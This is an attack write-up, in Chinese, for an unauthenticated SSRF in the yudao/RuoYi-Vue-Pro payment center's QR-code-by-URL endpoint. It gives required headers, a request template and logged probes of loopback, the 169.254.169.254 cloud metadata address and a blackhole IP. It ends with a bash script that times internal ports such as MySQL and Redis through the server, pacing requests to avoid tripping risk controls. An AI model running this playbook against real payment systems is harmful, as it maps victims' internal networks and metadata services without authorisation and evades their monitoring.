# 芋道 yudao 支付中心 scan-qrcode-by-url —— 未鉴权服务端 URL 抓取（二维码解码回显）

## 概述
`PUT /pay-api/pay/scan-qrcode-by-url?imgUrl=<url>` 是支付中心「扫二维码付款」流程里的一环：前端把用户上传/粘贴的二维码图片地址交给后端，后端抓图并解码。该接口**匿名可达、无任何 URL 白名单**，于是变成：

1. 带内容回显的 SSRF（抓图 → 解码二维码 → 把文本 `data` 返回）；
2. 内网/云元数据地址的盲探测原语（按连接耗时与错误码区分端口开放 / 拒绝 / 超时）。

## 前置条件
| 项 | 要求 |
|---|---|
| 目标 | yudao / RuoYi-Vue-Pro 系支付中心，存在 `pay-api` 前缀 |
| 方法 | `PUT`，`Content-Type: application/json`，body `{}` |
| 头 | `welcome: <SPA 常量>`、`user-type: <SPA 常量>`（取自目标 `app.js`） |
| 会话 | **无**（零 Cookie / 零 token） |
| 网络 | `--noproxy '*'` 直连；有时需 `--resolve` 钉源站 |

## 请求模板
```
PUT /pay-api/pay/scan-qrcode-by-url?imgUrl=<URL-ENCODED> HTTP/1.1
Host: <pay-host>
welcome: <welcome-const>
user-type: <user-type-const>
Content-Type: application/json;charset=UTF-8
User-Agent: Mozilla/5.0 ... Chrome/130.0.0.0

{}
```

## 实测三发（原文回显）
```
# ① 阳性对照：公共二维码图床，内容 QAPROBE14452
imgUrl=https%3A%2F%2Fapi.qrserver.com%2Fv1%2Fcreate-qr-code%2F%3Fsize%3D150x150%26data%3DQAPROBE14452
→ 200 {"code":0,"data":"QAPROBE14452","msg":""}                 time≈2s

# ② 本机关闭端口：立即被拒 —— 基线
imgUrl=http%3A%2F%2F127.0.0.1%3A1%2Fqaprobe.png
→ 200 {"code":1801029001,"msg":"二维码[http://127.0.0.1:1/qaprobe.png]解析错误：无法解析"}   time=1.60s

# ③ 云元数据 link-local：等待超时
imgUrl=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F
→ 同款错误文案                                                     time=9.51s

# ④ 不可路由黑洞 IP:81：等待超时
imgUrl=http%3A%2F%2F10.255.255.1%3A81%2Fqaprobe.png
→ 同款错误文案                                                     time=14.78s
```

三档耗时梯度 1.60s / 9.51s / 14.78s，且 IP 字面量（无 DNS）同样成立 ⇒ **出站 TCP connect 由支付服务器发起**，不是本地格式校验。

## 判据
- 阳性：`code==0` 且 `data` 逐字等于塞进二维码的文本 → 外呼 + 读回成立（最硬）。
- 盲探：固定顺序打「已关闭端口 → link-local → 黑洞 IP」，耗时单调上升（约 1.5s / 9.5s / 15s）即证明可达性可被区分。
- 负结论：全部 URL 同一条错误且耗时无差异 → 视为被 SSRF 过滤，不要写 SSRF。

## 能力边界
- 只有**能解码出二维码的图片**才有内容回显；JSON/HTML 内网接口只能盲探。
- 元数据地址返回文本、不是二维码 ⇒ 只能证明网络可达，不能证明能读出凭据。
- 时间判据噪声大：每个点至少 3 次并取中位数，必须带阳性对照 + 本地拒绝端口基线。

## 常见坑
1. 漏 `welcome` / `user-type` → 返回 403 或 SPA HTML（非 JSON），误判「接口不存在」。
2. 用 GET / 空 body → 命中另一分支，回参数错误。
3. 走系统代理 → 出站发生在代理侧，耗时判据全假。
4. CDN 缓存同名 URL 的响应 → 加随机 query（如 `&_r=<rand>`）破缓存后重测。

## 探测脚本（批量端口时序）
```bash
H='https://<pay-host>'; UA='Mozilla/5.0 ... Chrome/130.0.0.0'
for t in 127.0.0.1:1 127.0.0.1:3306 127.0.0.1:6379 169.254.169.254 10.255.255.1:81; do
  u=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote('http://'+sys.argv[1]+'/qaprobe.png',safe=''))" "$t")
  printf '%-22s ' "$t"
  curl -sk --noproxy '*' -m 40 -o /tmp/r.json -w '%{time_total}s ' -X PUT \
    -H "welcome: <welcome-const>" -H "user-type: <usertype-const>" \
    -H 'Content-Type: application/json' -A "$UA" \
    "$H/pay-api/pay/scan-qrcode-by-url?imgUrl=$u" -d '{}'
  head -c 120 /tmp/r.json; echo
  sleep 11   # 保持与现网节奏一致，降低风控误判
done
```
